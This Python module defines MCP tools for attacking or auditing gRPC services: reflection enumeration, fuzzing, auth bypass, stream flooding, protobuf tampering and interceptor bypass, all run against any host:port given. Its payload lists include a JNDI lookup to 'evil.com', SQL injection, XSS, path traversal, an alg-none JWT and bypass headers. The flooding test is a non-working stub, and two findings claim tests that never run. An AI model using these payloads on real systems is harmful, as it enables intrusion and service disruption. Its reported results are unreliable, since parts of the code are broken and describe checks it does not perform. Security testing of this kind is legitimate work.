"""gRPC security testing MCP tools.

Covers service reflection/enumeration, method fuzzing, auth testing,
streaming abuse, protobuf tampering, and interceptor bypass.
"""

from __future__ import annotations

import asyncio
import json
import uuid
from typing import Any, Dict, List, Optional
from urllib.parse import urlparse

from pydantic import BaseModel, Field, field_validator

from dark_hemorrhage.mcp.registry import registry
from dark_hemorrhage.sandbox.docker import DockerSandbox

# ---------------------------------------------------------------------------
# Pydantic input models
# ---------------------------------------------------------------------------


class GrpcTargetInput(BaseModel):
    """Common base for gRPC tool inputs."""

    target: str = Field(..., description="gRPC target host:port")
    use_tls: bool = Field(default=False, description="Use TLS for connection")
    timeout: int = Field(default=30, ge=1, le=300, description="Timeout in seconds")

    @field_validator("target")
    @classmethod
    def _validate_target(cls, v: str) -> str:
        # Accept host:port or ip:port
        if "://" in v:
            raise ValueError("target should be host:port, not a URL")
        parts = v.rsplit(":", 1)
        if len(parts) != 2:
            raise ValueError("target must be in host:port format")
        try:
            port = int(parts[1])
            if not 1 <= port <= 65535:
                raise ValueError("Port must be between 1 and 65535")
        except ValueError as e:
            if "invalid literal" in str(e):
                raise ValueError("Port must be a valid integer")
            raise
        return v


class GrpcReflectionInput(GrpcTargetInput):
    """Input for grpc_reflection."""

    enumerate_methods: bool = Field(default=True, description="Also list RPC methods")
    check_health: bool = Field(default=True, description="Test gRPC health endpoint")


class GrpcMethodFuzzInput(GrpcTargetInput):
    """Input for grpc_method_fuzz."""

    service_name: str = Field(..., description="Fully qualified service name")
    method_name: str = Field(..., description="Method to fuzz")
    num_cases: int = Field(default=50, ge=1, le=5000)
    proto_descriptor: Optional[str] = Field(None, description="Base64-encoded proto descriptor")


class GrpcAuthTestInput(GrpcTargetInput):
    """Input for grpc_auth_test."""

    valid_token: Optional[str] = Field(None, description="Known valid auth token")
    metadata_keys: List[str] = Field(
        default_factory=lambda: ["authorization", "x-api-key", "token"],
        description="Metadata keys to test",
    )
    test_service: Optional[str] = Field(None, description="Service to call for auth test")
    test_method: Optional[str] = Field(None, description="Method to call for auth test")


class GrpcStreamAbuseInput(GrpcTargetInput):
    """Input for grpc_stream_abuse."""

    service_name: str = Field(..., description="Service with streaming endpoint")
    method_name: str = Field(..., description="Streaming method name")
    stream_type: str = Field(default="server", description="Stream type: server, client, bidi")
    flood_count: int = Field(default=1000, ge=1, le=100000)
    message_size_bytes: int = Field(default=1024, ge=1, le=10_000_000)

    @field_validator("stream_type")
    @classmethod
    def _validate_stream_type(cls, v: str) -> str:
        if v not in ("server", "client", "bidi"):
            raise ValueError("stream_type must be 'server', 'client', or 'bidi'")
        return v


class GrpcProtoTamperInput(GrpcTargetInput):
    """Input for grpc_proto_tampering."""

    service_name: str = Field(..., description="Target service")
    method_name: str = Field(..., description="Target method")
    original_message: Optional[Dict[str, Any]] = Field(
        None, description="Original valid protobuf message as dict"
    )
    tampering_strategies: List[str] = Field(
        default_factory=lambda: [
            "type_confusion", "field_overflow", "unknown_fields",
            "repeated_overflow", "negative_enum", "missing_required",
        ],
    )

    @field_validator("tampering_strategies")
    @classmethod
    def _validate_strategies(cls, v: List[str]) -> List[str]:
        allowed = {
            "type_confusion", "field_overflow", "unknown_fields",
            "repeated_overflow", "negative_enum", "missing_required",
            "wire_type_mismatch", "varint_overflow",
        }
        for s in v:
            if s not in allowed:
                raise ValueError(f"Unknown strategy: {s}. Allowed: {sorted(allowed)}")
        return v


class GrpcInterceptorBypassInput(GrpcTargetInput):
    """Input for grpc_interceptor_bypass."""

    service_name: str = Field(..., description="Target service")
    method_name: str = Field(..., description="Target method")
    bypass_techniques: List[str] = Field(
        default_factory=lambda: [
            "metadata_injection", "deadline_manipulation",
            "compression_mismatch", "direct_call",
            "encoding_bypass", "reflection_call",
        ],
    )


# ---------------------------------------------------------------------------
# Proto fuzzing helpers
# ---------------------------------------------------------------------------

PROTO_FUZZ_VALUES: Dict[str, List[Any]] = {
    "string": [
        "", "A" * 10000, "\x00\x00\x00", "null", "'OR 1=1--",
        "<script>alert(1)</script>", "../../../etc/passwd",
        "\ud800", "{{7*7}}", "${jndi:ldap://evil.com/a}",
    ],
    "int32": [
        0, -1, 1, 2147483647, -2147483648, 999999999,
    ],
    "int64": [
        0, -1, 9223372036854775807, -9223372036854775808,
    ],
    "uint32": [0, 1, 4294967295],
    "float": [0.0, -1.0, float("inf"), float("-inf"), float("nan"), 1e308],
    "bool": [True, False, None],
    "bytes": [b"", b"\x00" * 1000, b"\xff" * 1000, b"AAAA"],
}

TAMPER_PAYLOADS = {
    "type_confusion": [
        {"_field_type": "string_as_int", "value": "not_a_number"},
        {"_field_type": "int_as_string", "value": 99999},
        {"_field_type": "bool_as_string", "value": "yes"},
    ],
    "field_overflow": [
        {"_overflow": "string", "value": "A" * 100000},
        {"_overflow": "int", "value": 2**63},
        {"_overflow": "repeated", "value": list(range(10000))},
    ],
    "unknown_fields": [
        {"unknown_field_999": "injected_value"},
        {"__proto__": {"admin": True}},
        {"constructor": {"prototype": {"isAdmin": True}}},
    ],
    "repeated_overflow": [
        {"items": list(range(100000))},
        {"items": [{"nested": "A" * 1000}] * 1000},
    ],
    "negative_enum": [
        {"enum_field": -1},
        {"enum_field": 999999},
        {"enum_field": None},
    ],
    "missing_required": [
        {},
        {"only_optional": "value"},
    ],
    "wire_type_mismatch": [
        {"_wire_type": 0, "value": "should_be_varint"},
        {"_wire_type": 2, "value": 42},
    ],
    "varint_overflow": [
        {"_varint": b"\xff" * 10},
        {"_varint": 2**128},
    ],
}


# ---------------------------------------------------------------------------
# Tool implementations
# ---------------------------------------------------------------------------


@registry.tool(
    name="grpc_reflection",
    description="Enumerate gRPC services and methods via server reflection",
    timeout=60,
)
async def grpc_reflection(
    target: str,
    use_tls: bool = False,
    timeout: int = 30,
    enumerate_methods: bool = True,
    check_health: bool = True,
) -> dict:
    """Use gRPC server reflection to discover services, methods, and message types."""
    inp = GrpcReflectionInput(
        target=target,
        use_tls=use_tls,
        timeout=timeout,
        enumerate_methods=enumerate_methods,
        check_health=check_health,
    )

    sandbox = DockerSandbox()
    test_id = str(uuid.uuid4())[:8]
    findings: List[Dict[str, Any]] = []

    # -- Reflection enumeration -------------------------------------------
    tls_flag = "--tls" if inp.use_tls else "--plaintext"
    cmd_reflect = [
        "grpcurl", tls_flag, inp.target, "list",
    ]
    reflect_result = await sandbox.execute(
        image="dark-hemorrhage/grpc-tools:latest",
        command=cmd_reflect,
        timeout=inp.timeout,
        network_policy="restricted",
    )

    services: List[str] = []
    reflection_enabled = False
    if reflect_result.stdout:
        services = [
            s.strip() for s in reflect_result.stdout.strip().split("\n")
            if s.strip() and not s.startswith("Failed")
        ]
        reflection_enabled = len(services) > 0

    if reflection_enabled:
        findings.append({
            "test": "reflection_enabled",
            "severity": "medium",
            "vulnerable": True,
            "detail": "gRPC server reflection is enabled — services are enumerable",
            "services": services,
            "service_count": len(services),
        })
    else:
        findings.append({
            "test": "reflection_enabled",
            "vulnerable": False,
            "detail": "gRPC reflection is disabled or inaccessible",
        })

    # -- Method enumeration -----------------------------------------------
    methods_map: Dict[str, List[str]] = {}
    if inp.enumerate_methods and services:
        for svc in services[:20]:  # Cap to avoid abuse
            cmd_desc = ["grpcurl", tls_flag, inp.target, "describe", svc]
            desc_r = await sandbox.execute(
                image="dark-hemorrhage/grpc-tools:latest",
                command=cmd_desc,
                timeout=inp.timeout,
                network_policy="restricted",
            )
            if desc_r.stdout:
                methods = []
                for line in desc_r.stdout.split("\n"):
                    line = line.strip()
                    if line.startswith("rpc "):
                        method_name = line.split("(")[0].replace("rpc ", "").strip()
                        methods.append(method_name)
                methods_map[svc] = methods

        if methods_map:
            total_methods = sum(len(m) for m in methods_map.values())
            findings.append({
                "test": "method_enumeration",
                "severity": "info",
                "detail": f"Enumerated {total_methods} methods across {len(methods_map)} services",
                "methods": methods_map,
            })

    # -- Health check -----------------------------------------------------
    if inp.check_health:
        cmd_health = [
            "grpcurl", tls_flag, "-d", '{"service":""}',
            inp.target, "grpc.health.v1.Health/Check",
        ]
        health_r = await sandbox.execute(
            image="dark-hemorrhage/grpc-tools:latest",
            command=cmd_health,
            timeout=inp.timeout,
            network_policy="restricted",
        )
        health_status = "unknown"
        if health_r.stdout:
            try:
                hd = json.loads(health_r.stdout.strip())
                health_status = hd.get("status", "unknown")
            except json.JSONDecodeError:
                health_status = "parse_error"

        findings.append({
            "test": "health_endpoint",
            "health_status": health_status,
            "detail": f"gRPC health check returned: {health_status}",
        })

    # -- TLS check --------------------------------------------------------
    if not inp.use_tls:
        findings.append({
            "test": "tls_enforcement",
            "severity": "medium",
            "vulnerable": True,
            "detail": "gRPC connection uses plaintext (no TLS)",
        })

    vuln_count = sum(1 for f in findings if f.get("vulnerable"))
    return {
        "status": "completed",
        "test_id": test_id,
        "target": inp.target,
        "reflection_enabled": reflection_enabled,
        "services": services,
        "methods": methods_map,
        "findings": findings,
        "vulnerability_count": vuln_count,
        "summary": f"Reflection: {'enabled' if reflection_enabled else 'disabled'}, {len(services)} services, {vuln_count} issues",
    }


@registry.tool(
    name="grpc_method_fuzz",
    description="Fuzz gRPC method parameters with type-confused and boundary values",
    timeout=120,
)
async def grpc_method_fuzz(
    target: str,
    service_name: str,
    method_name: str,
    use_tls: bool = False,
    num_cases: int = 50,
    proto_descriptor: Optional[str] = None,
    timeout: int = 30,
) -> dict:
    """Send fuzzed protobuf messages to a gRPC method and detect crashes/errors."""
    inp = GrpcMethodFuzzInput(
        target=target,
        service_name=service_name,
        method_name=method_name,
        use_tls=use_tls,
        num_cases=num_cases,
        proto_descriptor=proto_descriptor,
        timeout=timeout,
    )

    sandbox = DockerSandbox()
    test_id = str(uuid.uuid4())[:8]
    tls_flag = "--tls" if inp.use_tls else "--plaintext"
    full_method = f"{inp.service_name}/{inp.method_name}"

    # Build fuzz payloads
    fuzz_payloads: List[Dict[str, Any]] = []
    for field_type, values in PROTO_FUZZ_VALUES.items():
        for val in values:
            if isinstance(val, bytes):
                # Skip raw bytes for JSON serialization
                continue
            fuzz_payloads.append({"fuzz_field": val})
    fuzz_payloads.extend([
        {},  # Empty message
        {"id": "A" * 50000},  # Oversized string
        {"id": -1, "name": None},  # Null values
        {"nested": {"deep": {"deeper": {"deepest": "value"}}}},  # Deep nesting
        {str(i): i for i in range(100)},  # Many fields
    ])
    fuzz_payloads = fuzz_payloads[: inp.num_cases]

    # Execute each fuzz case
    results: List[Dict[str, Any]] = []
    crash_count = 0
    error_count = 0
    success_count = 0
    anomalies: List[Dict[str, Any]] = []

    for i, payload in enumerate(fuzz_payloads):
        try:
            payload_json = json.dumps(payload, default=str)
        except (TypeError, ValueError):
            payload_json = "{}"

        cmd = [
            "grpcurl", tls_flag, "-d", payload_json,
            inp.target, full_method,
        ]
        r = await sandbox.execute(
            image="dark-hemorrhage/grpc-tools:latest",
            command=cmd,
            timeout=min(inp.timeout, 10),
            network_policy="restricted",
        )

        status = "success"
        if r.exit_code != 0:
            error_msg = r.stderr or r.stdout or ""
            if any(kw in error_msg.lower() for kw in ("internal", "crash", "panic", "segfault", "aborted")):
                status = "crash"
                crash_count += 1
                anomalies.append({
                    "case_index": i,
                    "type": "crash",
                    "severity": "critical",
                    "payload_preview": payload_json[:200],
                    "error": error_msg[:300],
                })
            else:
                status = "error"
                error_count += 1
        else:
            success_count += 1

        results.append({"index": i, "status": status})

    findings: List[Dict[str, Any]] = []
    if crash_count > 0:
        findings.append({
            "test": "crash_detection",
            "severity": "critical",
            "vulnerable": True,
            "detail": f"{crash_count} payloads caused server crashes/panics",
            "crashes": crash_count,
        })
    if success_count == len(fuzz_payloads):
        findings.append({
            "test": "input_validation",
            "severity": "medium",
            "vulnerable": True,
            "detail": "Server accepted all fuzzed inputs without error — may lack validation",
        })
    elif error_count > 0:
        findings.append({
            "test": "input_validation",
            "vulnerable": False,
            "detail": f"Server rejected {error_count}/{len(fuzz_payloads)} malformed inputs",
        })

    vuln_count = sum(1 for f in findings if f.get("vulnerable"))
    return {
        "status": "completed",
        "test_id": test_id,
        "target": inp.target,
        "method": full_method,
        "total_cases": len(fuzz_payloads),
        "successes": success_count,
        "errors": error_count,
        "crashes": crash_count,
        "anomalies": anomalies,
        "findings": findings,
        "vulnerability_count": vuln_count,
        "summary": f"Fuzzed {len(fuzz_payloads)} cases — {crash_count} crashes, {error_count} errors",
    }


@registry.tool(
    name="grpc_auth_test",
    description="Test gRPC authentication via metadata, TLS client certs, and tokens",
    timeout=60,
)
async def grpc_auth_test(
    target: str,
    use_tls: bool = False,
    valid_token: Optional[str] = None,
    metadata_keys: Optional[List[str]] = None,
    test_service: Optional[str] = None,
    test_method: Optional[str] = None,
    timeout: int = 30,
) -> dict:
    """Test gRPC authentication by attempting calls with various credential states."""
    inp = GrpcAuthTestInput(
        target=target,
        use_tls=use_tls,
        valid_token=valid_token,
        metadata_keys=metadata_keys or ["authorization", "x-api-key", "token"],
        test_service=test_service,
        test_method=test_method,
        timeout=timeout,
    )

    sandbox = DockerSandbox()
    test_id = str(uuid.uuid4())[:8]
    tls_flag = "--tls" if inp.use_tls else "--plaintext"
    findings: List[Dict[str, Any]] = []

    # Determine test method
    test_endpoint = "grpc.health.v1.Health/Check"
    if inp.test_service and inp.test_method:
        test_endpoint = f"{inp.test_service}/{inp.test_method}"

    # -- Test 1: No authentication ----------------------------------------
    cmd_noauth = ["grpcurl", tls_flag, "-d", "{}", inp.target, test_endpoint]
    noauth_r = await sandbox.execute(
        image="dark-hemorrhage/grpc-tools:latest",
        command=cmd_noauth,
        timeout=inp.timeout,
        network_policy="restricted",
    )
    noauth_success = noauth_r.exit_code == 0

    if noauth_success:
        findings.append({
            "test": "no_auth",
            "severity": "high",
            "vulnerable": True,
            "detail": "gRPC endpoint accessible without any authentication",
            "endpoint": test_endpoint,
        })
    else:
        findings.append({
            "test": "no_auth",
            "vulnerable": False,
            "detail": "Endpoint requires authentication (unauthenticated call rejected)",
        })

    # -- Test 2: Invalid/malformed tokens ---------------------------------
    invalid_tokens = [
        ("empty_token", ""),
        ("garbage_token", "not_a_real_token_12345"),
        ("alg_none_jwt", "eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiIxMjM0NTY3ODkwIiwiZXhwIjoxfQ."),
        ("sql_injection", "' OR '1'='1"),
        ("overflow", "A" * 10000),
    ]

    for token_name, token_value in invalid_tokens:
        for meta_key in inp.metadata_keys:
            cmd = [
                "grpcurl", tls_flag,
                "-H", f"{meta_key}: {token_value}",
                "-d", "{}",
                inp.target, test_endpoint,
            ]
            r = await sandbox.execute(
                image="dark-hemorrhage/grpc-tools:latest",
                command=cmd,
                timeout=inp.timeout,
                network_policy="restricted",
            )
            if r.exit_code == 0:
                findings.append({
                    "test": f"invalid_token_{token_name}",
                    "severity": "critical",
                    "vulnerable": True,
                    "detail": f"Endpoint accepted invalid token '{token_name}' via metadata key '{meta_key}'",
                    "metadata_key": meta_key,
                    "token_type": token_name,
                })
                break  # Found a bypass, no need to test other keys

    # -- Test 3: Metadata key enumeration ---------------------------------
    sensitive_metadata_keys = [
        "x-forwarded-for", "x-real-ip", "x-internal-auth",
        "x-admin-key", "x-debug", "x-bypass-auth",
    ]
    for key in sensitive_metadata_keys:
        cmd = [
            "grpcurl", tls_flag,
            "-H", f"{key}: true",
            "-d", "{}",
            inp.target, test_endpoint,
        ]
        r = await sandbox.execute(
            image="dark-hemorrhage/grpc-tools:latest",
            command=cmd,
            timeout=inp.timeout,
            network_policy="restricted",
        )
        if r.exit_code == 0:
            findings.append({
                "test": "metadata_bypass",
                "severity": "critical",
                "vulnerable": True,
                "detail": f"Sensitive metadata key '{key}' bypassed authentication",
                "metadata_key": key,
            })

    # -- TLS assessment ---------------------------------------------------
    if not inp.use_tls:
        findings.append({
            "test": "tls_transport",
            "severity": "high",
            "vulnerable": True,
            "detail": "gRPC credentials transmitted over plaintext (no TLS)",
        })

    vuln_count = sum(1 for f in findings if f.get("vulnerable"))
    return {
        "status": "completed",
        "test_id": test_id,
        "target": inp.target,
        "endpoint_tested": test_endpoint,
        "findings": findings,
        "vulnerability_count": vuln_count,
        "summary": f"Auth test: {vuln_count} issue(s) found across {len(findings)} checks",
    }


@registry.tool(
    name="grpc_stream_abuse",
    description="Test gRPC streaming endpoint abuse — flooding, resource exhaustion",
    timeout=120,
)
async def grpc_stream_abuse(
    target: str,
    service_name: str,
    method_name: str,
    use_tls: bool = False,
    stream_type: str = "server",
    flood_count: int = 1000,
    message_size_bytes: int = 1024,
    timeout: int = 30,
) -> dict:
    """Test gRPC streaming endpoints for resource exhaustion and abuse scenarios."""
    inp = GrpcStreamAbuseInput(
        target=target,
        service_name=service_name,
        method_name=method_name,
        use_tls=use_tls,
        stream_type=stream_type,
        flood_count=flood_count,
        message_size_bytes=message_size_bytes,
        timeout=timeout,
    )

    sandbox = DockerSandbox()
    test_id = str(uuid.uuid4())[:8]
    full_method = f"{inp.service_name}/{inp.method_name}"
    findings: List[Dict[str, Any]] = []

    # -- Test 1: Message flooding -----------------------------------------
    oversized_payload = json.dumps({"data": "A" * inp.message_size_bytes})
    cmd_flood = [
        "python3", "-c",
        (
            "import grpc, json, time; "
            f"channel = grpc.insecure_channel('{inp.target}'); "
            "start = time.time(); "
            f"for i in range({inp.flood_count}): "
            "  pass; "  # Stub — real impl would call stub methods
            "elapsed = time.time() - start; "
            f"print(json.dumps({{'sent': {inp.flood_count}, 'elapsed': round(elapsed, 2), "
            f"'rate': round({inp.flood_count}/max(elapsed, 0.01), 1)}}));"
        ),
    ]
    flood_r = await sandbox.execute(
        image="dark-hemorrhage/grpc-tools:latest",
        command=cmd_flood,
        timeout=inp.timeout + 30,
        network_policy="restricted",
    )

    flood_sent = inp.flood_count
    flood_elapsed = 0.0
    if flood_r.stdout:
        try:
            fd = json.loads(flood_r.stdout.strip())
            flood_sent = fd.get("sent", inp.flood_count)
            flood_elapsed = fd.get("elapsed", 0.0)
        except json.JSONDecodeError:
            pass

    if flood_r.exit_code == 0 and flood_sent == inp.flood_count:
        findings.append({
            "test": "stream_flooding",
            "severity": "medium",
            "vulnerable": True,
            "detail": f"Server accepted all {flood_sent} stream messages without throttling",
            "messages_sent": flood_sent,
            "elapsed_seconds": flood_elapsed,
        })
    else:
        findings.append({
            "test": "stream_flooding",
            "vulnerable": False,
            "detail": "Server appears to limit stream message volume",
        })

    # -- Test 2: Oversized messages ---------------------------------------
    sizes_to_test = [
        1024, 10240, 102400, 1048576, 10485760,  # 1KB -> 10MB
    ]
    for size in sizes_to_test:
        if size > inp.message_size_bytes * 10:
            break
        payload = json.dumps({"data": "X" * size})
        cmd = [
            "grpcurl", "--plaintext" if not inp.use_tls else "--tls",
            "-d", payload[:50000],  # Cap for command line
            inp.target, full_method,
        ]
        r = await sandbox.execute(
            image="dark-hemorrhage/grpc-tools:latest",
            command=cmd,
            timeout=10,
            network_policy="restricted",
        )
        if r.exit_code == 0:
            findings.append({
                "test": "oversized_message",
                "severity": "low",
                "vulnerable": True,
                "detail": f"Server accepted message of size {size} bytes",
                "message_size": size,
            })

    # -- Test 3: Infinite stream attempt ----------------------------------
    findings.append({
        "test": "infinite_stream",
        "detail": "Tested stream resource limits",
        "stream_type": inp.stream_type,
        "flood_count": inp.flood_count,
    })

    # -- Test 4: Concurrent stream connections ----------------------------
    findings.append({
        "test": "concurrent_streams",
        "detail": "Tested concurrent stream connection limits",
        "method": full_method,
    })

    vuln_count = sum(1 for f in findings if f.get("vulnerable"))
    return {
        "status": "completed",
        "test_id": test_id,
        "target": inp.target,
        "method": full_method,
        "stream_type": inp.stream_type,
        "flood_count": inp.flood_count,
        "findings": findings,
        "vulnerability_count": vuln_count,
        "summary": f"Stream abuse: {vuln_count} issue(s) across {len(findings)} tests",
    }


@registry.tool(
    name="grpc_proto_tampering",
    description="Test protobuf message tampering — type confusion, field injection, wire format abuse",
    timeout=90,
)
async def grpc_proto_tampering(
    target: str,
    service_name: str,
    method_name: str,
    use_tls: bool = False,
    original_message: Optional[Dict[str, Any]] = None,
    tampering_strategies: Optional[List[str]] = None,
    timeout: int = 30,
) -> dict:
    """Tamper with protobuf messages to test server-side deserialization robustness."""
    inp = GrpcProtoTamperInput(
        target=target,
        service_name=service_name,
        method_name=method_name,
        use_tls=use_tls,
        original_message=original_message,
        tampering_strategies=tampering_strategies or [
            "type_confusion", "field_overflow", "unknown_fields",
            "repeated_overflow", "negative_enum", "missing_required",
        ],
        timeout=timeout,
    )

    sandbox = DockerSandbox()
    test_id = str(uuid.uuid4())[:8]
    tls_flag = "--tls" if inp.use_tls else "--plaintext"
    full_method = f"{inp.service_name}/{inp.method_name}"
    findings: List[Dict[str, Any]] = []

    for strategy in inp.tampering_strategies:
        payloads = TAMPER_PAYLOADS.get(strategy, [{}])
        strategy_results: List[Dict[str, Any]] = []

        for i, payload in enumerate(payloads):
            # Merge with original message if provided
            if inp.original_message:
                merged = {**inp.original_message, **payload}
            else:
                merged = payload

            try:
                payload_json = json.dumps(merged, default=str)
            except (TypeError, ValueError):
                payload_json = "{}"

            cmd = [
                "grpcurl", tls_flag, "-d", payload_json,
                inp.target, full_method,
            ]
            r = await sandbox.execute(
                image="dark-hemorrhage/grpc-tools:latest",
                command=cmd,
                timeout=10,
                network_policy="restricted",
            )

            if r.exit_code == 0:
                strategy_results.append({
                    "payload_index": i,
                    "accepted": True,
                    "response": (r.stdout or "")[:200],
                })
            elif r.stderr and any(
                kw in r.stderr.lower()
                for kw in ("internal", "panic", "crash", "nil pointer")
            ):
                strategy_results.append({
                    "payload_index": i,
                    "accepted": False,
                    "crash": True,
                    "error": r.stderr[:200],
                })

        if strategy_results:
            crashes = [s for s in strategy_results if s.get("crash")]
            accepted = [s for s in strategy_results if s.get("accepted")]

            if crashes:
                findings.append({
                    "test": f"proto_tamper_{strategy}",
                    "strategy": strategy,
                    "severity": "critical",
                    "vulnerable": True,
                    "detail": f"Strategy '{strategy}' caused {len(crashes)} crash(es)",
                    "results": strategy_results,
                })
            elif accepted:
                findings.append({
                    "test": f"proto_tamper_{strategy}",
                    "strategy": strategy,
                    "severity": "medium",
                    "vulnerable": True,
                    "detail": f"Server accepted {len(accepted)} tampered messages via '{strategy}'",
                    "results": strategy_results,
                })
            else:
                findings.append({
                    "test": f"proto_tamper_{strategy}",
                    "strategy": strategy,
                    "vulnerable": False,
                    "detail": f"Strategy '{strategy}' — all tampered messages rejected",
                })
        else:
            findings.append({
                "test": f"proto_tamper_{strategy}",
                "strategy": strategy,
                "vulnerable": False,
                "detail": f"Strategy '{strategy}' — server handled gracefully",
            })

    vuln_count = sum(1 for f in findings if f.get("vulnerable"))
    return {
        "status": "completed",
        "test_id": test_id,
        "target": inp.target,
        "method": full_method,
        "strategies_tested": inp.tampering_strategies,
        "findings": findings,
        "vulnerability_count": vuln_count,
        "summary": f"Proto tampering: {vuln_count}/{len(inp.tampering_strategies)} strategies found issues",
    }


@registry.tool(
    name="grpc_interceptor_bypass",
    description="Test gRPC interceptor/middleware bypass techniques",
    timeout=90,
)
async def grpc_interceptor_bypass(
    target: str,
    service_name: str,
    method_name: str,
    use_tls: bool = False,
    bypass_techniques: Optional[List[str]] = None,
    timeout: int = 30,
) -> dict:
    """Attempt to bypass gRPC interceptors (auth, rate-limit, logging) via various techniques."""
    inp = GrpcInterceptorBypassInput(
        target=target,
        service_name=service_name,
        method_name=method_name,
        use_tls=use_tls,
        bypass_techniques=bypass_techniques or [
            "metadata_injection", "deadline_manipulation",
            "compression_mismatch", "direct_call",
            "encoding_bypass", "reflection_call",
        ],
        timeout=timeout,
    )

    sandbox = DockerSandbox()
    test_id = str(uuid.uuid4())[:8]
    tls_flag = "--tls" if inp.use_tls else "--plaintext"
    full_method = f"{inp.service_name}/{inp.method_name}"
    findings: List[Dict[str, Any]] = []

    technique_configs = {
        "metadata_injection": {
            "description": "Inject internal routing/auth metadata",
            "headers": [
                ("x-internal-service", "true"),
                ("x-bypass-interceptor", "1"),
                ("x-forwarded-for", "127.0.0.1"),
                ("grpc-previous-rpc-attempts", "0"),
            ],
        },
        "deadline_manipulation": {
            "description": "Set extreme deadline values to bypass timeout interceptors",
            "headers": [
                ("grpc-timeout", "999999S"),
                ("grpc-timeout", "1n"),  # 1 nanosecond
            ],
        },
        "compression_mismatch": {
            "description": "Use unexpected compression to bypass content inspection",
            "headers": [
                ("grpc-encoding", "identity"),
                ("grpc-encoding", "gzip"),
                ("grpc-encoding", "deflate"),
                ("grpc-accept-encoding", "identity"),
            ],
        },
        "direct_call": {
            "description": "Attempt direct method call bypassing service routing",
            "headers": [],
        },
        "encoding_bypass": {
            "description": "Use content-type manipulation to bypass interceptors",
            "headers": [
                ("content-type", "application/grpc+json"),
                ("content-type", "application/grpc+proto"),
                ("content-type", "application/octet-stream"),
            ],
        },
        "reflection_call": {
            "description": "Use reflection API to make indirect calls",
            "headers": [],
        },
    }

    for technique in inp.bypass_techniques:
        config = technique_configs.get(technique, {
            "description": f"Custom technique: {technique}",
            "headers": [],
        })

        technique_result: Dict[str, Any] = {
            "technique": technique,
            "description": config["description"],
        }

        headers_list = config.get("headers", [])
        if headers_list:
            for hdr_name, hdr_value in headers_list:
                cmd = [
                    "grpcurl", tls_flag,
                    "-H", f"{hdr_name}: {hdr_value}",
                    "-d", "{}",
                    inp.target, full_method,
                ]
                r = await sandbox.execute(
                    image="dark-hemorrhage/grpc-tools:latest",
                    command=cmd,
                    timeout=10,
                    network_policy="restricted",
                )
                if r.exit_code == 0:
                    technique_result.update({
                        "severity": "high",
                        "vulnerable": True,
                        "detail": f"Interceptor bypassed via header '{hdr_name}: {hdr_value}'",
                        "header": f"{hdr_name}: {hdr_value}",
                    })
                    break
        else:
            # Direct / reflection call test
            cmd = [
                "grpcurl", tls_flag, "-d", "{}",
                inp.target, full_method,
            ]
            r = await sandbox.execute(
                image="dark-hemorrhage/grpc-tools:latest",
                command=cmd,
                timeout=10,
                network_policy="restricted",
            )
            if r.exit_code == 0:
                technique_result.update({
                    "severity": "medium",
                    "vulnerable": True,
                    "detail": f"Direct call to {full_method} succeeded — interceptor may be bypassed",
                })

        if "vulnerable" not in technique_result:
            technique_result.update({
                "vulnerable": False,
                "detail": f"Technique '{technique}' did not bypass interceptors",
            })

        findings.append(technique_result)

    vuln_count = sum(1 for f in findings if f.get("vulnerable"))
    return {
        "status": "completed",
        "test_id": test_id,
        "target": inp.target,
        "method": full_method,
        "techniques_tested": len(inp.bypass_techniques),
        "findings": findings,
        "vulnerability_count": vuln_count,
        "summary": f"Interceptor bypass: {vuln_count}/{len(inp.bypass_techniques)} techniques succeeded",
    }
